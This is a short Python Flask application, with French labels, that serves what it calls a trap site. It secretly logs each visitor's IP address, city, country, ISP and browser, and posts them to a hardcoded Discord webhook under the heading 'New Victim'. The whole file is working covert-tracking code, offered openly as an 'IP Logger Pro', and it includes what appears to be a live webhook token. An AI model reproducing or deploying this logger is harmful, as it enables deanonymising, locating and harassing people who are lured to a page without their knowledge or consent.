from flask import Flask, request, send_file, jsonify
from discord_webhook import DiscordWebhook, DiscordEmbed
import requests
from datetime import datetime

app = Flask(__name__)

WEBHOOK_URL = "https://discord.com/api/webhooks/1470832121764516125/ZYv8ZpeRJILT_Ry35zIPALvXv33xDI6dnobkzwmBfA0yLX-VMfU0kXWuy15iVhsg3TGp"

@app.route('/')
def index():
    return send_file('index.html')

@app.route('/log')
def log_ip():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    
    try:
        geo = requests.get(f'http://ip-api.com/json/{ip}').json()
        user_agent = request.headers.get('User-Agent', 'Unknown')
        
        embed = DiscordEmbed(
            title="🎯 Nouvelle Victime !",
            description="Quelqu'un a visité ton site piège",
            color=0xFF0000
        )
        
        embed.add_embed_field(name="🌐 IP", value=ip, inline=False)
        embed.add_embed_field(name="📍 Pays", value=geo.get('country', 'N/A'), inline=True)
        embed.add_embed_field(name="🏙️ Ville", value=geo.get('city', 'N/A'), inline=True)
        embed.add_embed_field(name="📡 ISP", value=geo.get('isp', 'N/A'), inline=False)
        embed.add_embed_field(name="💻 Navigateur", value=user_agent[:100], inline=False)
        embed.add_embed_field(name="🕐 Heure", value=datetime.now().strftime("%d/%m/%Y %H:%M:%S"), inline=False)
        
        embed.set_footer(text="IP Logger Pro")
        embed.set_timestamp()
        
        hook = DiscordWebhook(url=WEBHOOK_URL)
        hook.add_embed(embed)
        hook.execute()
        
    except Exception as e:
        print(f"Erreur: {e}")
    
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)